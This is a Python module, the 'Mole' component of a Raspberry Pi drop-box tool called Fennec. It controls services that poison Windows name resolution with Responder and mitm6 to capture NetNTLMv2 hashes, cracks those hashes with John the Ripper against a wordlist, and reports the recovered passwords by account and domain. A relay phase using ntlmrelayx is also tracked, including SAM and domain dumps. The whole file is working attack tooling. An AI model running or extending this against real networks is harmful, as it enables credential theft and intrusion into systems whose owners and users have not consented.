"""Mole engine. Mole is Fennec's drop-box module: plug the Pi into a LAN over
Ethernet, start the module, and it coerces Windows hosts into authenticating to
the Pi (Responder for LLMNR/NBT-NS/mDNS poisoning, mitm6 for rogue DHCPv6/DNS),
captures their NetNTLMv2 hashes, maps the subnet, and cracks the captured hashes
offline with John. It reports recovered passwords, the accounts and domain seen,
the hosts found, and a one-line verdict.

The capture runs as root in the fennec-mole systemd service (the orchestrator
/usr/local/bin/fennec-mole). This module starts and stops that service, reads the
loot it writes under /tmp/fennec-mole, and runs the offline cracking pass.
"""
import os
import re
import json
import glob
import time
import subprocess
import threading
from activity_safety import read_unit_states, IDLE, BUSY, UNKNOWN

LOOT = "/tmp/fennec-mole"
HASHES_FILE = os.path.join(LOOT, "hashes.txt")
CRACKED_FILE = os.path.join(LOOT, "cracked.json")
HOSTS_FILE = os.path.join(LOOT, "hosts.json")
META_FILE = os.path.join(LOOT, "meta.json")
# John writes its pot/log/session next to its binary by default (/opt/john/run,
# root-owned). Point it at the loot dir so it can run as the launcher's user.
POT_FILE = os.path.join(LOOT, "john.pot")
JOHN_SESSION = os.path.join(LOOT, "mole")

SERVICE = "fennec-mole"
RELAY_SERVICE = "fennec-mole-relay"
RELAY_DIR = os.path.join(LOOT, "relay")

# Responder writes its loot under its own install dir; the path varies by install
# (git checkout vs package), so we read from every known location.
RESPONDER_LOG_DIRS = ["/opt/Responder/logs", "/usr/share/responder/logs"]

# NetNTLMv2 cracking needs John "jumbo" (built to /opt/john by install.sh); the
# Debian "john" package lacks the netntlmv2 format. Fall back to it if jumbo is
# absent, so the engine still imports.
JOHN_BIN = "/opt/john/run/john" if os.path.exists("/opt/john/run/john") else "john"
WORDLIST = "/usr/share/wordlists/rockyou.txt"
CRACK_MAX_SECONDS = 300

# A NetNTLMv2 line looks like:  user::DOMAIN:serverchallenge:ntproof:blob
_RE_NETNTLMV2 = re.compile(r"^([^:]+)::([^:]*):[0-9a-fA-F]+:[0-9a-fA-F]+:[0-9a-fA-F]+")

crack_state = {"running": False, "done": False, "found": 0, "started": 0,
               "error": None}
_lock = threading.Lock()


def _systemctl(action, service):
    try:
        subprocess.run(
            ["sudo", "-n", "/usr/bin/systemctl", action, service],
            check=True, capture_output=True, timeout=20,
        )
        return True
    except Exception:
        return False


def activity_observation():
    """One read-only observation; partial or uncertain evidence never means idle."""
    units = (SERVICE + ".service", RELAY_SERVICE + ".service")
    states = read_unit_states(units)
    with _lock:
        worker = dict(crack_state)
    return {"capture": states.get(units[0], UNKNOWN),
            "relay": states.get(units[1], UNKNOWN), "worker": worker}


def _observed_flag(state):
    return True if state == BUSY else False if state == IDLE else None


def is_active():
    return _observed_flag(activity_observation()["capture"])


def start():
    """Start the capture service (it clears old loot itself on launch)."""
    return _systemctl("start", SERVICE)


def stop():
    return _systemctl("stop", SERVICE)


def _read_json(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return default


def _hash_lines():
    """Every NetNTLMv2 line we can see, from the consolidated loot file and from
    Responder's own log directories, de-duplicated."""
    lines = set()
    sources = [HASHES_FILE]
    for d in RESPONDER_LOG_DIRS:
        sources.extend(glob.glob(os.path.join(d, "*NTLMv2*.txt")))
    for path in sources:
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = line.strip()
                    if _RE_NETNTLMV2.match(line):
                        lines.add(line)
        except OSError:
            continue
    return sorted(lines)


def _accounts():
    """Captured accounts, de-duplicated by (domain, user), newest hash kept."""
    seen = {}
    for line in _hash_lines():
        m = _RE_NETNTLMV2.match(line)
        if not m:
            continue
        user = m.group(1)
        domain = m.group(2) or ""
        key = (domain.lower(), user.lower())
        seen[key] = {"user": user, "domain": domain, "hash": line}
    return list(seen.values())


def _cracked(warnings=None):
    """Map 'user' (lowercase) -> recovered password, from the last John pass."""
    data = _read_json(CRACKED_FILE, None)
    if not isinstance(data, dict):
        if warnings is not None:
            warnings.append("Result report unavailable")
        return {}
    return {k.lower(): v for k, v in data.items()}


def _verdict(accounts, cracked, activity):
    """Report observations, not a conclusion about the entire network."""
    if activity is None:
        return {"level": "warning", "label": "State unavailable", "detail": "Activity not confirmed"}
    if any(a["user"].lower() in cracked for a in accounts):
        return {"level": "warning", "label": "Review required", "detail": "Limited observations; not a network-wide assessment"}
    if accounts:
        return {"level": "warning", "label": "Results available", "detail": "Observations are not proof of security"}
    return {"level": "idle", "label": "Activity observed" if activity else "Idle",
            "detail": "No confirmed result to display"}


def snapshot():
    """JSON-able report for the Mole screen."""
    accounts = _accounts()
    warnings = []
    cracked = _cracked(warnings)
    hosts = _read_json(HOSTS_FILE, None)
    meta = _read_json(META_FILE, None)
    if not isinstance(meta, dict):
        warnings.append("Metadata unavailable")
        meta = {}
    if not isinstance(hosts, list) or not all(isinstance(h, dict) for h in hosts):
        warnings.append("Host report unavailable")
        hosts = None
    observation = activity_observation()
    active = _observed_flag(observation["capture"])
    relay_active = _observed_flag(observation["relay"])
    worker = observation["worker"]
    flags = (active, relay_active, worker.get("running"))
    busy_count = sum(v is True for v in flags)
    activity = ("conflict" if busy_count > 1 else "unknown" if any(v is None for v in flags)
                else "capture" if active else "relay" if relay_active
                else "worker" if worker.get("running") else "idle")

    out_accounts = []
    for a in accounts:
        pw = cracked.get(a["user"].lower())
        out_accounts.append({
            "user": a["user"],
            "domain": a["domain"],
            "password": pw,
            "cracked": pw is not None,
        })
    out_accounts.sort(key=lambda a: (not a["cracked"], a["domain"].lower(), a["user"].lower()))

    # Most common domain among captured accounts.
    counts = {}
    for a in accounts:
        d = a["domain"]
        if d:
            counts[d] = counts.get(d, 0) + 1
    domain = max(counts, key=counts.get) if counts else None

    return {
        "active": active,
        "activity": activity,
        "report_warnings": warnings,
        "iface": meta.get("iface"),
        "subnet": meta.get("subnet"),
        "domain": domain,
        "accounts": out_accounts,
        "passwords": sum(1 for a in out_accounts if a["cracked"]),
        "hosts": hosts if isinstance(hosts, list) else [],
        "host_count": len(hosts) if hosts is not None else None,
        "verdict": _verdict(accounts, cracked, None if activity in ("unknown", "conflict") else activity != "idle"),
        "cracking": worker["running"],
        "crack": {
            "running": worker["running"],
            "done": worker["done"],
            "found": worker["found"],
            "started": worker["started"],
            "max": CRACK_MAX_SECONDS,
            "error": worker["error"],
        },
        "relay": relay_snapshot(relay_active),
    }


def _crack_worker(hash_lines):
    found = {}
    error = None
    try:
        os.makedirs(LOOT, exist_ok=True)
        with open(HASHES_FILE, "w", encoding="utf-8") as f:
            f.write("\n".join(hash_lines) + "\n")
        if not os.path.exists(WORDLIST):
            error = "wordlist missing"
        else:
            r = subprocess.run(
                [JOHN_BIN, "--format=netntlmv2", "--pot=" + POT_FILE,
                 "--session=" + JOHN_SESSION, "--wordlist=" + WORDLIST,
                 "--max-run-time=" + str(CRACK_MAX_SECONDS), HASHES_FILE],
                capture_output=True, text=True, timeout=CRACK_MAX_SECONDS + 60,
            )
            if "Unknown ciphertext format" in (r.stderr + r.stdout):
                error = "needs John jumbo"
        if error is None:
            show = subprocess.run(
                [JOHN_BIN, "--show", "--format=netntlmv2", "--pot=" + POT_FILE,
                 HASHES_FILE],
                capture_output=True, text=True, timeout=60,
            ).stdout
            for line in show.splitlines():
                # John --show prints:  user:password:...  (one per cracked hash)
                parts = line.split(":")
                if len(parts) >= 2 and parts[0] and parts[1]:
                    found[parts[0]] = parts[1]
            with open(CRACKED_FILE, "w", encoding="utf-8") as f:
                json.dump(found, f)
    except Exception:
        error = "crack failed"
    finally:
        with _lock:
            crack_state["running"] = False
            crack_state["done"] = True
            crack_state["found"] = len(found)
            crack_state["error"] = error


def crack():
    """Kick one offline John pass over the captured hashes (non-blocking)."""
    with _lock:
        if crack_state["running"] is not False:
            return False
        lines = _hash_lines()
        if not lines:
            return False
        crack_state["running"] = True
        crack_state["done"] = False
        crack_state["found"] = 0
        crack_state["error"] = None
        crack_state["started"] = int(time.time())
    try:
        threading.Thread(target=_crack_worker, args=(lines,), daemon=True).start()
    except Exception:
        # Do not retry or claim idle if thread initiation was not confirmed.
        with _lock:
            if crack_state["running"] is True:
                crack_state["running"] = None
                crack_state["error"] = "Worker start not confirmed"
        return False
    return True


# ---------- Active relay (phase 2) ----------

def is_relay_active():
    return _observed_flag(activity_observation()["relay"])


def start_relay():
    return _systemctl("start", RELAY_SERVICE)


def stop_relay():
    return _systemctl("stop", RELAY_SERVICE)


def _targets():
    out = []
    try:
        with open(os.path.join(RELAY_DIR, "targets.txt"), "r", encoding="utf-8") as f:
            out = [l.strip() for l in f if l.strip()]
    except OSError:
        pass
    return out


def relay_snapshot(active):
    """State of the active relay: targets found and loot produced so far."""
    targets = _targets()
    # Loot artifacts ntlmrelayx writes (relayed hashes, SAM/domain dumps), ignoring
    # our own working files.
    skip = {"run.log", "scan.grep", "targets.txt"}
    arts, dumps = [], []
    try:
        for p in sorted(glob.glob(os.path.join(RELAY_DIR, "*"))):
            if os.path.isfile(p) and os.path.basename(p) not in skip:
                arts.append(os.path.basename(p))
    except OSError:
        pass
    try:
        for p in sorted(glob.glob(os.path.join(RELAY_DIR, "dump", "*"))):
            dumps.append(os.path.basename(p))
    except OSError:
        pass
    return {
        "active": active,
        "targets": len(targets),
        "smb_targets": sum(1 for t in targets if not t.startswith("ldaps://")),
        "dc_targets": sum(1 for t in targets if t.startswith("ldaps://")),
        "loot": arts[:20],
        "dumps": dumps[:20],
        "relayed": len(arts) + len(dumps),
    }
